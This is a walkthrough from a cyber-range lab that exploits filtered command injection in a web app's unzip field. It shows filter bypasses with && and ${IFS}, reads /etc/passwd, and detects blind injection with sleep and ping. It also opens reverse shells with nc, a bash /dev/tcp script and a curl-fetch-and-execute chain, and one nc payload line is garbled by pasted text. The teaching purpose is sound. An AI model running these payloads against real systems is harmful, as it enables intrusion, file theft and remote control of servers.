## **INTRODUCTION**

**Command Injection** is a web application vulnerability that allows for the execution of arbitrary commands on the host operating system. As we have learned from scenario [Command Injection 101](https://app.cyberranges.com/scenario/62c453d624b42e0007466a8c), command injection attacks are possible when an application passes unsafe user-supplied input.

We will exploit more advanced command injection vulnerabilities on the target site by bypassing the filters inside the unzip function. Our ultimate goal is to gain remote access to the system by obtaining a shell.

There are 2 types of Command Injection:

- Basic Command Injection -> We get a response from the site
    
- Blind Command Injection -> We don't get a response from the site
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI.

| **VM** | **IP**          | **Username** | **Password** |
| ------ | --------------- | ------------ | ------------ |
| Kali   | 192.168.125.200 | rangeadmin   | password_CR1 |
| App    | 192.168.125.150 | N/A          | N/A          |

For VPN access steps see the Rules section.

### Command Injection

Let's start by accessing Kali Linux and launching Firefox to load the target URL `http://192.168.125.150`.

The site appears as shown in the image below:

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/da4a9c99_site.png)

We can notice an upload function for uploading a zip file. Then, if we scroll down further, we can also see a field to put the name of a zip file for unzipping. To understand the functionalities and limitations of the web app, we can first create some test files. We'll start by creating a text file with some junk text, saving it, and then compressing it to any name we want.

In this scenario, we will create a file named `final.txt`.

> Note: In order to function as we want, create only a text file and then compress it with zip.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/9a4e18fb_zipofile.png)

I've just compressed final.txt to [final.zip](http://final.zip). Now, let's head back to the site and press the browse button. Choose the zipped file you created, then click "submit" after selecting it.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/6a2d4478_fileuploaded.png)

Now let's scroll down to the "Unzip your file" section and enter the name of the file we uploaded. In my case, it is [final.zip](http://final.zip).

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/730b6d99_outputunzip.png)

After clicking "Submit!", the output "inflating: final.txt" confirms the zip file was unzipped. This suggests the unzip function is currently working as intended.

Now, to test for vulnerabilities, let's upload the zip file again and try injecting a payload during the unzip process.

Payload:

```
final.zip||id
```

Let's see if we get any output from this.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/81a3e9c6_blockedpayload.png)

It seems like the web application is blocking the payload, specifically the pipe character. Another payload that is used in command injection instead of `||` is `;` . Try it to see if it is filtered or not.

```
final.zip;id
```

Again, the same output. The filter seems to be blocking us from injecting the `id` command. What if we try the `&&` character?

```
final.zip&&id
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/ac2b3cfe_gotid.png)

The filter does not seem to block the ampersand character (&) and we successfully executed the `id` command. This indicates a potential command injection vulnerability.

Let's try more commands.

> Don't forget to upload the zip file again.

```
final.zip&&ls -la
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/730b6d99_outputunzip.png)

We don't get any output of the `ls -la` command, hinting that the space is also blocked and not allowed by the filters.

There is a bypass for the space filter known as IFS (Internal Field Separator). IFS specifies how words on the command prompt are delimited. We can exploit this by using `${IFS}` to escape the white-space blocking.

```
final.zip&&ls${IFS}-la
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/09de2cf5_bypassspace.png)

Great, it works! The ls -la command functions as expected, outputting the directory's last file, which is "js".

Let's try to get etc/passwd

```
final.zip&&cat${IFS}/etc/passwd
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/7b303daa_etcpasswd.png)

Good, we retrieved the last line of output from the /etc/passwd file. Since the server seems to be using a system call like `system` or `shell_exec` to execute commands, it only outputs the last line.

To retrieve the first line of the /etc/passwd file, we can try the payload below:

```
final.zip&&head${IFS}-1${IFS}/etc/passwd
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/2a7d2d01_headoption.png)

Good, we can see the root user on the first line. This confirms our access to the /etc/passwd file. We can manually output additional rows using commands like `head -2` for the second row, or `head -3` for the third row, and so on.

Now we can proceed to our next objective, gaining a privileged shell. To achieve this, we will be using netcat.

```
nc -lnvp 4444
```

Then on unzip field, we paste the below command.

> Don't forget to upload the zip file again.

```
final.zip&&nc${IFS}-e${IFS}/bin/baDon't forget to upload the zip file again.sh/${IFS}192.168.125.200${IFS}4444
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/d77622f2_dropshell.png)

Seems like the request has been made but the shell drops away and closes.

We can try another method to get the shell which is more difficult and has some more steps.

_Step 1_:

We create a bash file and paste this code inside:

```
#!/bin/bash
sh -i >& /dev/tcp/192.168.125.200/4444 0>&1
```

_Step 2_:

We run a simple python HTTP server in the terminal:

> Be sure to open it in the same directory you created the bash file above.

```
python3 -m http.server
```

Then in another terminal tab:

```
nc -lnvp 4444
```

_Step 3_:

Here's how to build our final payload: it can be done in a step-by-step manner or directly, as shown below:

```
final.zip&&curl${IFS}192.168.125.200:8000/shell.sh${IFS}-o${IFS}/tmp/shell.sh&&chmod${IFS}+x${IFS}/tmp/shell.sh&&bash${IFS}/tmp/shell.sh 
```

Let's understand better what we have built.

So the `final.zip` is the file that triggers command injection vulnerability

`curl${IFS}192.168.125.200:8000/shell.sh` is the request made to the python server to take the shell payload

`-o${IFS}/tmp/shell.sh` is outputting the shell.sh to tmp directory in the server of the site

`chmod${IFS}+x${IFS}/tmp/shell.sh` is giving permission to be able to execute later

`bash${IFS}/tmp/shell.sh` executes the shell.sh file

> Now that we have everything ready we paste the final payload to the vulnerable field. Don't forget to upload the zip file again.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/c99c96dc_pythonserver.png)

Verifying that the request is sent to the Python server, we quickly switch to the other terminal tab where netcat is waiting for connections.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/7d6aee26_gotshell.png)

Good, we got the shell. We can use `whoami`, `ls` , `id` and `pwd` commands to verify that we are in the web directory.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/f303f755_pwd.png)

### Blind Command Injection

**Blind OS Injection** refers to situations where the application doesn't reveal the output of executed commands in its HTTP response. These vulnerabilities can still be exploited with different techniques. Now, let's identify this type of injection on the same site we exploited. We can utilize the `sleep` function to detect blind command injection.

> Note: I have created another zip file named test.zip, you can use the previous one if you want.

First, we will upload the zip file and then navigate to the unzip function and paste the following payload:

```
test.zip&&sleep${IFS}5
```

Our observation suggests a potential blind OS injection vulnerability. The delayed response (approximately 5 seconds) indicates the application might be executing the injected command without revealing any output on the user interface.

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/941d0662_blindsleep.png)

To demonstrate a blind OS injection technique, we can craft a payload that attempts a network ping. To ping our attacker machine using the blind injection we first need to open Wireshark, choose the `eth0` interface, apply the ICMP filter, and press the button 'Start capturing packets'.

Paste the following payload in the unzip function:

```
test.zip&&ping${IFS}-c${IFS}4${IFS}192.168.125.200
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/2d5e8a6d_pingwireshark.png)

We observed four ICMP requests originating from the server at _192.168.125.150_. These requests were directed to our attacker machine at _192.168.125.200_. This demonstrates how Blind OS Injection can be used for network communication.

Furthermore, since our VMs lack internet access, we'll use a simple Python HTTP server to showcase making a web request to another web application.

Open the terminal and run:

```
python -m http.server
```

Navigate to the site. upload the zip file again and run the payload below:

```
test.zip&&curl${IFS}192.168.125.200:8000
```

![](https://cdn.cyberranges.com/public/user/63e6119e03272a001da1170a/926af1ac_webrequest.png)

## **Conclusion**

We have successfully exploited advanced common and blind Command injection vulnerabilities.

Go ahead and answer the questions provided.